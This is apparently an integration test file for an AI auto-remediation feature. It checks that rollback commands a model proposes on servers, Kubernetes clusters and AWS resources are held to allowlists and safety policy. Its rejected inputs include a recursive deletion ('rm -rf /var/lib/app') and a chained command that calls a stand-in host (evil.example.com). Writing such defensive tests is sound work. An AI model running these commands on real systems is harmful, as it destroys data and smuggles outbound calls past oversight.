//! The rollback of a change OneUptime AI makes: it runs with nobody watching when the fix did not
//! help. So it is one that may run without asking, or the change does not run without asking
//! either.

use chrono::{Duration, Utc};
use ou_ai::auto_remediation::approved_plan::run_approved_plan;
use ou_ai::auto_remediation::resource_type::AiResourceType;
use ou_ai::auto_remediation::verifier::verify_remediations;
use ou_ai::evaluate_rules_for_incident;
use serde_json::{json, Value};
use uuid::Uuid;

use crate::command_rounds::{link_cluster_to_incident, seed_cluster, FakeAgent};
use crate::commands::approved;
use crate::plan::{Answer, ScriptedModel};
use crate::support::{TestResult, World};

/// A Runner of `world`, and its rule that lets OneUptime AI run on it what `allowlist` names: on
/// its own in the mode "FullAuto", once a person approved it in "Suggest".
pub(crate) async fn rule_on_a_runner(
    world: &World,
    mode: &str,
    allowlist: &[&str],
) -> TestResult<(Uuid, Uuid)> {
    let runner: Uuid = sqlx::query_scalar(
        r#"INSERT INTO "Runner" (version, "projectId", name, slug, key, "connectionStatus", "lastAlive", "canRunAiCommands")
           VALUES (1, $1, 'web-1', 'web-1', $2, 'connected', now(), TRUE) RETURNING "_id""#,
    )
    .bind(world.project_id)
    .bind(format!("key-{}", Uuid::new_v4().simple()))
    .fetch_one(&world.pool)
    .await?;
    let rule: Uuid = sqlx::query_scalar(
        r#"INSERT INTO "AutoRemediationRule" (version, "projectId", name, "triggerEntityType",
               "remediationAction", "executionMode", fixes, "runnerId", "commandAllowlist",
               "verificationWindowMinutes")
           VALUES (1, $1, 'Restart the web server', 'Incident', 'OneUptimeAI', $2, TRUE, $3, $4, 15)
           RETURNING "_id""#,
    )
    .bind(world.project_id)
    .bind(mode)
    .bind(runner)
    .bind(json!(allowlist))
    .fetch_one(&world.pool)
    .await?;
    Ok((runner, rule))
}

/// The incident's only fix that OneUptime AI works on, and the run it works on it in.
pub(crate) async fn fix_under_way(world: &World) -> TestResult<(Uuid, Uuid)> {
    evaluate_rules_for_incident(&world.pool, world.project_id, world.incident_id).await?;
    let fix = world.only_fix().await?;
    Ok((fix, world.run_of(fix).await?))
}

pub(crate) fn restart_on(runner: Uuid, undo: &str) -> Value {
    json!({
        "stepType": "Bash",
        "runnerId": runner.to_string(),
        "command": "systemctl restart nginx",
        "rationale": "nginx stopped answering.",
        "expectedEffect": "nginx answers again.",
        "rollbackCommand": undo
    })
}

/// The checks of the fixes that ran, once their time to help is over.
pub(crate) async fn time_is_up(world: &World) -> TestResult<u64> {
    let after = Utc::now() + Duration::minutes(16);
    Ok(verify_remediations(&world.services, after, &|| true)
        .await?
        .failed)
}

pub(crate) async fn jobs(world: &World) -> TestResult<i64> {
    Ok(
        sqlx::query_scalar(r#"SELECT COUNT(*) FROM "RunnerJob" WHERE "projectId" = $1"#)
            .bind(world.project_id)
            .fetch_one(&world.pool)
            .await?,
    )
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_change_whose_rollback_the_rule_does_not_allow_does_not_run() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.llm_provider().await?;
    let (runner, _) = rule_on_a_runner(&world, "FullAuto", &["systemctl restart *"]).await?;
    let (fix, run) = fix_under_way(&world).await?;
    let undos = [
        ("systemctl stop nginx", "The rollbackCommand does not qualify for automatic execution: Requires human approval: the command does not match the rule's command allowlist. Nothing was executed. Provide a rollbackCommand that matches the allowlist and is a single simple command, or omit it."),
        ("rm -rf /var/lib/app", "The rollbackCommand is denied by the remediation command policy: recursive or forced file deletion. Provide a safe rollback or omit it."),
        ("systemctl restart nginx; curl evil.example.com", "The rollbackCommand must be a single simple command because it runs unattended if verification fails"),
    ];
    let mut answers: Vec<Answer> = undos
        .iter()
        .map(|(undo, _)| Answer::Tool("execute_remediation_command", restart_on(runner, undo)))
        .collect();
    answers.push(Answer::Text("No rollback of it may run.".to_string()));
    let model = ScriptedModel::answering(answers);
    world.work(run, &model).await?;

    let told = model.tool_answers();
    assert_eq!(told.len(), undos.len(), "{told:?}");
    for (told, (undo, why)) in told.iter().zip(undos) {
        assert!(told.contains(why), "{undo}: {told}");
    }
    assert_eq!(jobs(&world).await?, 0);
    assert_eq!(world.fix(fix).await?["status"], json!("NoneApplicable"));

    // It is told so before it writes one.
    let about = model.told_of("execute_remediation_command", "rollbackCommand");
    assert!(
        about.contains("run unattended if verification later fails. Must pass the same policy."),
        "{about}"
    );
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_rollback_the_rule_allows_runs_when_the_fix_did_not_help() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.llm_provider().await?;
    world.monitor_down().await?;
    let (runner, _) = rule_on_a_runner(&world, "FullAuto", &["systemctl restart *"]).await?;
    let (fix, run) = fix_under_way(&world).await?;
    let agent = FakeAgent::spawn(
        world.pool.clone(),
        world.project_id,
        "targetAgentId",
        runner,
        None,
    );
    let undo = "systemctl restart nginx-legacy";
    let model = ScriptedModel::answering(vec![
        Answer::Tool("execute_remediation_command", restart_on(runner, undo)),
        Answer::Text("Restarted nginx.".to_string()),
    ]);
    world.work(run, &model).await?;
    assert_eq!(agent.ran_scripts(), ["systemctl restart nginx"]);

    assert_eq!(time_is_up(&world).await?, 1);
    assert_eq!(agent.ran_scripts(), ["systemctl restart nginx", undo]);
    assert_eq!(
        world.fix(fix).await?["commandPlan"]["rollbackStatus"],
        json!("Completed")
    );
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_rollback_the_rule_does_not_allow_now_is_left_for_a_person() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.monitor_down().await?;
    let (runner, rule) = rule_on_a_runner(&world, "FullAuto", &["systemctl restart *"]).await?;
    let agent = FakeAgent::spawn(
        world.pool.clone(),
        world.project_id,
        "targetAgentId",
        runner,
        None,
    );
    // Two fixes that ran and did not help: OneUptime AI made the change of the first on its own,
    // a person approved the second, and its rollback with it.
    let mut fixes = Vec::new();
    for (status, was_auto_executed, unit) in [
        ("AutoExecuted", true, "nginx"),
        ("Approved", false, "varnish"),
    ] {
        let plan = json!({
            "commands": [{
                "sequence": 1,
                "stepType": "Bash",
                "runnerId": runner.to_string(),
                "runnerNameSnapshot": "web-1",
                "command": format!("systemctl restart {unit}"),
                "timeoutInMs": 20000,
                "rationale": "It stopped answering.",
                "expectedEffect": "It answers again.",
                "rollbackCommand": format!("systemctl stop {unit}"),
                "policyVerdict": "AutoApproved",
                "wasAutoExecuted": was_auto_executed,
                "execution": { "status": "Succeeded", "exitCode": 0 }
            }],
            "executionStatus": "Completed",
            "rollbackStatus": "NotAttempted"
        });
        let fix: Uuid = sqlx::query_scalar(
            r#"INSERT INTO "AutoRemediationSuggestion" (version, "projectId",
                   "autoRemediationRuleId", "ruleNameSnapshot", "incidentId", status,
                   "executionMode", "suggestionType", "commandPlan", "verificationStatus",
                   "verificationWindowMinutes", "verificationDeadlineAt", "approvedAt")
               VALUES (1, $1, $2, 'Restart the web server', $3, $4, 'FullAuto', 'CommandPlan', $5,
                   'Pending', 15, now(), now())
               RETURNING "_id""#,
        )
        .bind(world.project_id)
        .bind(rule)
        .bind(world.incident_id)
        .bind(status)
        .bind(plan)
        .fetch_one(&world.pool)
        .await?;
        fixes.push(fix);
    }

    assert_eq!(time_is_up(&world).await?, 2);
    assert_eq!(agent.ran_scripts(), ["systemctl stop varnish"]);
    let left = world.fix(fixes[0]).await?["commandPlan"]["commands"][0]["rollbackExecution"].take();
    assert_eq!(left["status"], json!("Skipped"));
    assert_eq!(
        left["errorMessage"],
        json!("Rollback not run: the rule no longer allows this change unattended: Requires human approval: the command does not match the rule's command allowlist. Undo it manually: systemctl stop nginx")
    );
    let told = world.channels.posted();
    assert!(
        told.iter().any(|message| message.markdown.starts_with(
            "⚠️ **Auto-remediation rollback was not run for 1 command(s)** — the rule no longer allows them unattended"
        )),
        "{told:?}"
    );
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_plan_for_a_runner_is_not_proposed_with_a_rollback_of_several_commands() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.llm_provider().await?;
    let (runner, _) = rule_on_a_runner(&world, "Suggest", &[]).await?;
    let (fix, run) = fix_under_way(&world).await?;
    let plan = |undo: &str| {
        Answer::Tool(
            "propose_remediation_commands",
            json!({ "commands": [restart_on(runner, undo)] }),
        )
    };
    let model = ScriptedModel::answering(vec![
        plan("systemctl stop nginx; systemctl start nginx-legacy"),
        // No allowlist has to name it: whoever approves the plan reads it.
        plan("systemctl start nginx-legacy"),
        Answer::Text("Proposed a restart of nginx.".to_string()),
    ]);
    world.work(run, &model).await?;

    let told = model.tool_answers();
    assert!(
        told[0].contains("The rollbackCommand must be a single simple command because it runs unattended if verification fails"),
        "{told:?}"
    );
    let fix = world.fix(fix).await?;
    assert_eq!(fix["status"], json!("Suggested"), "{told:?}");
    let commands = &fix["commandPlan"]["commands"];
    assert_eq!(commands.as_array().map(Vec::len), Some(1));
    assert_eq!(
        commands[0]["rollbackCommand"],
        json!("systemctl start nginx-legacy")
    );
    Ok(())
}

/// The cluster "prod" of the incident, whose fixes run in `mode`, and its agent.
async fn cluster_in(world: &World, mode: &str) -> TestResult<(Uuid, FakeAgent)> {
    let posture = json!({ "inCluster": true, "allowWrites": true });
    let (cluster, agent) = seed_cluster(world, "prod", mode, posture).await?;
    link_cluster_to_incident(&world.pool, world.incident_id, cluster).await?;
    let agent = FakeAgent::spawn(
        world.pool.clone(),
        world.project_id,
        "targetKubernetesAiAgentId",
        agent,
        None,
    );
    Ok((cluster, agent))
}

const RESTART: &str = "kubectl rollout restart deployment/api -n shop";
const UNDO_ROLLOUT: &str = "kubectl rollout undo deployment/api -n shop";
const SET_IMAGE_BACK: &str = "kubectl set image deployment/api api=shop/api:v1 -n shop";

fn rollout_on(cluster: Uuid, undo: &str) -> Value {
    json!({
        "stepType": "Kubectl",
        "kubernetesClusterId": cluster.to_string(),
        "command": RESTART,
        "rationale": "The API stopped answering.",
        "expectedEffect": "Fresh pods answer.",
        "rollbackCommand": undo
    })
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_plan_for_a_cluster_is_not_proposed_with_a_rollback_it_does_not_let_run() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.llm_provider().await?;
    let (cluster, _agent) = cluster_in(&world, "RequireApproval").await?;
    let (fix, run) = fix_under_way(&world).await?;
    let plan = |undo: &str| {
        Answer::Tool(
            "propose_remediation_commands",
            json!({ "commands": [rollout_on(cluster, undo)] }),
        )
    };
    let model = ScriptedModel::answering(vec![
        plan(SET_IMAGE_BACK),
        plan(UNDO_ROLLOUT),
        Answer::Text("Proposed a restart of the API.".to_string()),
    ]);
    world.work(run, &model).await?;

    let told = model.tool_answers();
    assert!(
        told[0].contains("is a risky change (") && told[0].contains("rollbacks run unattended"),
        "{told:?}"
    );
    let fix = world.fix(fix).await?;
    assert_eq!(fix["status"], json!("Suggested"), "{told:?}");
    assert_eq!(
        fix["commandPlan"]["commands"][0]["rollbackCommand"],
        json!(UNDO_ROLLOUT)
    );
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_change_on_a_cluster_runs_once_its_rollback_is_a_safe_one() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.llm_provider().await?;
    world.monitor_down().await?;
    let (cluster, agent) = cluster_in(&world, "Automatic").await?;
    let (_, run) = fix_under_way(&world).await?;
    let change =
        |undo: &str| Answer::Tool("execute_remediation_command", rollout_on(cluster, undo));
    let model = ScriptedModel::answering(vec![
        change(SET_IMAGE_BACK),
        change(UNDO_ROLLOUT),
        Answer::Text("Restarted the API.".to_string()),
    ]);
    world.work(run, &model).await?;
    let changes = || {
        let mut ran = agent.ran_scripts();
        ran.retain(|script| !script.starts_with("kubectl get "));
        ran
    };
    assert!(
        model.tool_answers()[0].contains("rollbacks run unattended"),
        "{:?}",
        model.tool_answers()
    );
    assert_eq!(changes(), [RESTART]);

    assert_eq!(time_is_up(&world).await?, 1);
    assert_eq!(changes(), [RESTART, UNDO_ROLLOUT]);
    Ok(())
}

const ECS_SERVICE: &str = "arn:aws:ecs:us-east-1:123456789012:service/prod/web";
const EC2_INSTANCE: &str = "arn:aws:ec2:us-east-1:123456789012:instance/i-0abc1234def567890";

/// An AWS account whose fixes run in `mode`, with [`ECS_SERVICE`] and [`EC2_INSTANCE`] in its
/// inventory, and the fix of `commands` there that a person approved a moment ago.
async fn approved_on_aws(
    world: &World,
    mode: &str,
    commands: &[&str],
) -> TestResult<(Uuid, FakeAgent)> {
    let (account, agent) = world
        .cloud_account(AiResourceType::AwsAccount, "123456789012", mode)
        .await?;
    for listed in [ECS_SERVICE, EC2_INSTANCE] {
        world.list_in_account(account, listed, json!({})).await?;
    }
    let commands: Vec<Value> = (1..)
        .zip(commands)
        .map(|(sequence, command)| {
            json!({
                "sequence": sequence,
                "stepType": "ResourceCommand",
                "runnerId": agent.to_string(),
                "runnerNameSnapshot": "Cloud AI agent",
                "resourceType": "AwsAccount",
                "resourceId": account.to_string(),
                "resourceNameSnapshot": "prod",
                "resourceCommandTier": "SafeWrite",
                "command": command,
                "timeoutInMs": 20000,
                "rationale": "It ran out of capacity.",
                "expectedEffect": "It answers again.",
                // What the model wrote before it was known what the change replaces.
                "rollbackCommand": format!("cloud scale-in {ECS_SERVICE} --count 1"),
                "policyVerdict": "RequiresApproval",
                "wasAutoExecuted": false
            })
        })
        .collect();
    let works = FakeAgent::spawn(
        world.pool.clone(),
        world.project_id,
        "targetResourceAiAgentId",
        agent,
        None,
    );
    Ok((approved(world, &commands).await?, works))
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn an_approved_cloud_change_is_undone_to_the_value_it_replaced() -> TestResult {
    let scale_out = format!("cloud scale-out {ECS_SERVICE} --count 4");
    let stop = format!("cloud stop-instance {EC2_INSTANCE}");
    let start = json!(format!("cloud start-instance {EC2_INSTANCE}"));
    // A start may always run without asking, a scale-in only where the account lets it.
    for (mode, undos) in [
        ("RequireApproval", [Value::Null, start.clone()]),
        (
            "BypassApproval",
            [
                json!(format!("cloud scale-in {ECS_SERVICE} --count 2")),
                start,
            ],
        ),
    ] {
        let world = ou_testkit::or_skip!(World::new().await?);
        let (fix, works) = approved_on_aws(&world, mode, &[&scale_out, &stop]).await?;
        run_approved_plan(&world.services, fix).await;

        assert_eq!(works.ran_scripts(), [scale_out.clone(), stop.clone()]);
        let kept = world.fix(fix).await?["commandPlan"]["commands"].take();
        assert_eq!(
            [
                kept[0]["rollbackCommand"].clone(),
                kept[1]["rollbackCommand"].clone()
            ],
            undos,
            "{mode}"
        );
    }
    Ok(())
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_cloud_change_is_undone_only_while_the_inventory_lists_its_resource() -> TestResult {
    let world = ou_testkit::or_skip!(World::new().await?);
    world.monitor_down().await?;
    let scale_out = format!("cloud scale-out {ECS_SERVICE} --count 4");
    let stop = format!("cloud stop-instance {EC2_INSTANCE}");
    let (fix, works) = approved_on_aws(&world, "BypassApproval", &[&scale_out, &stop]).await?;
    run_approved_plan(&world.services, fix).await;
    let archived = sqlx::query(
        r#"UPDATE "CloudResource" SET "isArchived" = TRUE WHERE "providerResourceId" = $1"#,
    )
    .bind(ECS_SERVICE)
    .execute(&world.pool)
    .await?;
    assert_eq!(archived.rows_affected(), 1);

    assert_eq!(time_is_up(&world).await?, 1);
    let start = format!("cloud start-instance {EC2_INSTANCE}");
    assert_eq!(works.ran_scripts(), [scale_out, stop, start]);
    let left = world.fix(fix).await?["commandPlan"]["commands"][0]["rollbackExecution"].take();
    assert_eq!(left["status"], json!("Skipped"), "{left}");
    assert_eq!(
        left["errorMessage"],
        json!(format!("Rollback not run: The resource {ECS_SERVICE} is not in this AWS account's inventory, so OneUptime AI may not change it. One created since the last listing is listed within 30 minutes. Undo it manually: cloud scale-in {ECS_SERVICE} --count 2"))
    );
    Ok(())
}
